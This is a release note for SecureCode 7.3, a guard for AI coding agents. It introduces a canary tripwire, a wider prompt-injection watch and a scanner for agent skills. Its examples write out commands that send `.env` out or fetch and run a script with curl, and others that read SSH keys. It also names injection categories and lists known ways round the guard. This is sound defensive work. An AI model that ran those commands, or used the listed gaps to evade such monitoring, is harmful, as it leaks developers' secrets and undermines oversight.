# SecureCode 7.3: tripwires, a guard that explains itself, and a scan for agent skills

7.3 adds four things a developer can use, closes the holes the eighth and ninth review rounds found in the command
guard, and makes the guard ask before work is thrown away for good.

## Where the ideas came from

Before this release we read nine public projects that protect AI coding agents and asked one question of each: what does
it do that SecureCode does not. Four ideas came out of that reading and were built here from scratch, in Python's standard
library, in SecureCode's own design. No code, rule text or pattern list was copied.

| Idea | Seen in | What SecureCode built |
|---|---|---|
| Ask the guard why | cc-safety-net (`explain`), nah (`test`, `log`) | `guard_switch.py explain` and `log` |
| A decoy file as a tripwire | claude-code-security-hooks (canary file) | `guard_switch.py canary`, enforced by the guard and the shield |
| Named kinds of injection text, and more places to look | Lasso claude-hooks | a wider `injection_watch.py` |
| A scan of agent skills before you trust them | Cisco skill-scanner | `scripts/skill_scan.py` |

These are independent projects. SecureCode is not affiliated with any of them, and reading their public code is not an
audit of them. One well known project was set aside on purpose: its licence gives no rights to the makers of AI coding tools or
anyone acting for them, so nothing in this release comes from it.

## What is new

**Ask the guard why (`explain` and `log`)**
- `guard_switch.py explain "<command>"` prints what the guard would answer for one command, in coding and in strict mode,
  and the reason. Nothing runs and nothing is written to the audit. `--powershell` reads the command as PowerShell.
- `guard_switch.py log [count] [--blocked]` prints the newest questions and refusals recorded for the project.
- Both clean control and direction characters out of what they print, because a recorded command can hold anything.

**A canary (off by default)**
- `guard_switch.py canary on` plants a decoy credential file in your home folder with a random value that nothing uses.
- If that value shows up in a command, a file the agent writes, an MCP call or a web request, the guard refuses the action
  and records it. It is also recognised as base64, hex, reversed, and split by quotes or `+`.
- If it shows up in the output of a tool, the secret shield masks it and tells the agent to stop and report.
- It is a tripwire, not a wall: a program that reads the decoy and sends it away by itself is not seen.
- `canary off` removes it. A file at that place that is not the decoy is never overwritten or removed.

**A wider injection watch**
- It now reads the output of shell commands, searches, web searches and subagents as well as files, web pages and MCP tools.
  An issue body printed by `gh issue view` is the classic way an instruction reaches an agent.
- It names what it saw in ten kinds: override, new-role, fake-boundary, authority, secrecy, exfiltration, agent-command,
  guard-off, role-json and prompt-leak.
- It reports a Latin word that holds a lookalike letter from the Cyrillic or Greek alphabet, and instruction-like text
  hidden in base64.
- It is still advisory: it adds a reminder that the content is data and never blocks. A rephrased or translated
  instruction passes. It no longer imports the scanner, so the hook starts faster.

**A scan for agent skills and plugins (`skill_scan.py`)**
- An offline, static scan of skill folders (a `SKILL.md` with its scripts). It never runs or imports what it scans.
- It checks the frontmatter, instruction text, hidden characters, what the bundled scripts do compared with the tools the
  skill declares, binary and archive files, hard-coded addresses, and it can pin a skill's files in a lock so a later
  change is reported.
- It can not prove a skill is safe. Obfuscated code can pass, and there is no model judging intent. Details, the check ids
  and the limits are in [docs/SKILL-SCAN.md](docs/SKILL-SCAN.md).

## What the guard now asks about or refuses

- **Files that run at the next start.** A write to the project's `.claude/settings.json`, `.claude/hooks/`, `.mcp.json`,
  the same files of Cursor, Gemini CLI and Codex, `.vscode/tasks.json`, `.devcontainer/devcontainer.json`, `.envrc` or
  `.husky/` asks first. 7.0 to 7.2 allowed these as ordinary repo content. Reading, diffing and committing them is quiet.
- **Where git sends the repository.** `git push`, `fetch`, `pull` and `ls-remote` with an address on the command line
  ask, and so do `git remote add`, `git remote set-url` and `git config remote.<name>.url`. `git push origin main` is quiet.
- **Work that can not be got back** asks, like `git reset --hard` always did: `git clean -f`, `git checkout .`,
  `git restore .`, `--force` on checkout and switch, `git stash drop` and `clear`, `git reflog expire`, `git gc --prune`,
  `git update-ref -d`, `git worktree remove --force`, `git rm -r .`, `rm -rf .` at the project root,
  `docker system prune -a`, `docker volume prune`, `docker compose down -v`. A managed install refuses them.
  One file, a dry run and a build folder stay quiet.
- **The cloud metadata address** (`169.254.169.254` and its other spellings and names) is refused in a shell command.
- **Round 8 (found in the 7.2.0 code):** a flag in front of a secret file name no longer hides it (`cat -n .env`,
  `od -c .env`, `hexdump -C ~/.ssh/id_rsa`); joined `curl` and `wget` options are read (`curl -d@.env URL`,
  `curl -sSLo x.sh URL && sh x.sh`); options of `git apply`, `git init`, `zip`, `cargo`, `gcc`, `rake`, `rails`, `yarn`,
  `pnpm`, `bun`, `mvn`, `gradle` and `dotnet` that write outside the project or run a program; and plain dumps of the
  environment (`env`, `printenv`, `export -p`).
- The installer now keeps unattended mode and the canary across a repair. Before, a policy file with unattended mode in
  it lost every owner setting on a repair.

## What did not change

The secure-coding rules, the scanners, the gate, the report and the signed update. Nothing that blocked before is allowed
now. Several things ask that did not ask before (the three groups above), so expect a question the first time an agent
edits `.mcp.json`, adds a git remote or runs `git clean -fdx`.

## Tests and review

- Tests: 9,566 passed and 16 skipped on Windows with Python 3.14 and pytest 8.4.2 on 2026-11-29 and 30 (9,340 in the main
  run and 226 for the skill scan). `tests/test_v7_engines.py` was left out of the local run, as for 7.2: it expects an
  empty tools folder and this machine has Bandit installed. One earlier run on the same code, made while three review
  agents were using the machine, had 13 failures that did not repeat in the clean run; they were not looked at one by
  one, and the timing tests are the likely cause. The CI run on the release commit is the reference: see the Actions tab. The first CI run of this
  branch passed on Linux and Windows with Python 3.10, 3.12 and 3.13 except for one test: the file list in MANIFEST.txt
  was out of date, which is fixed. The first run on main failed one job on a
  timing test of the skill scan (3.02 s of CPU against a limit of 3.0 on one Linux runner); the limit is now 10 s.
- Command guard, round 8 (on the 7.2.0 code): three high root causes, fixed (V73-01 to V73-03).
- Command guard, round 9 (on the 7.3 changes): 787 guard decisions compared between the old and the new guard, 17 checks
  with real git or NTFS, 266 everyday commands. No high finding and no case where the new guard allows what the old one
  stopped. Seven medium findings, all ways round the new 7.3 rules plus one false refusal, all fixed with tests
  (V73-R9-1 to V73-R9-8). The fixes of round 9 have not had a review round of their own.
- Skill scan: two review rounds. The first found two high and six medium problems (a cap that could hide a high finding,
  files that were never read while the result said PASS, a crash, a slow parser, missed shell and text forms, false
  alarms). The second, on the fixed code, again found two high and six medium (a byte order mark that hid a script, a
  hook command hidden by JSON escapes, limits that cut silently). All are fixed with tests (V73-SK1 to V73-SK4), and no
  first-round problem came back. The fixes of the second round have not been reviewed (V73-O3). This is why the skill
  scan is marked preview.
- Tools: Bandit and gitleaks on the changed files (one real result: bidirectional control characters had been written
  into a source file as characters, now written as escapes); the project's own gate on the repository in ci mode.
- These reviews were done by separate AI reviewers with their own test scripts. It is not a third-party audit.

## Open, stated plainly

- **No review round of the command guard has come back clean yet.** The root cause stays open (V72-O8, V73-O1): the guard
  knows a tool's risky options one by one, so an option or sub command it has not heard of is allowed.
- The new lists are lists. Not on them, and known: `.vscode/settings.json`, `.github/workflows/` and the MCP files of
  some other agents (next-run files); a piped PowerShell `Remove-Item`, `npx rimraf .`, `truncate -s 0 *` (work loss);
  a push to a remote that already exists is not checked for where it points; `CLAUDE.md` and `AGENTS.md` can be written
  without a question.
- The canary is not recognised as base32, UTF-16 base64, URL-encoded, lower-cased or split over two variables.
- The injection watch missed 26 of 33 realistic rephrasings in the review (polite task framing, a TODO addressed to the
  assistant, other languages). It catches the common shapes only.
- The metadata rule sees the address and its names, not a host name that merely resolves to it.
- Rolling back to 7.2 with the canary on: the 7.2 guard does not know the new policy key, reads the policy as invalid
  and behaves like a managed install (it refuses instead of asking). Run `canary off` before a roll back.
- Every other open item of 7.2 is still open. FINDINGS.json lists 37 open entries: 4 high, 9 medium, 24 low.

The command guard is a tripwire for an attended developer and for a task left running. It is not a sandbox, and no part
of this release has had a third-party audit. Use a container or a separate user account when the code an agent runs is
not trusted.

## Update

Installs from 7.0 on update by themselves: the daily task checks for a newer signed release and installs it, and an
unsigned, changed or older release is refused. A new install: paste the prompt from the README into your AI coding tool.
Restart the AI tool after the update so the wider injection watch hook is loaded.
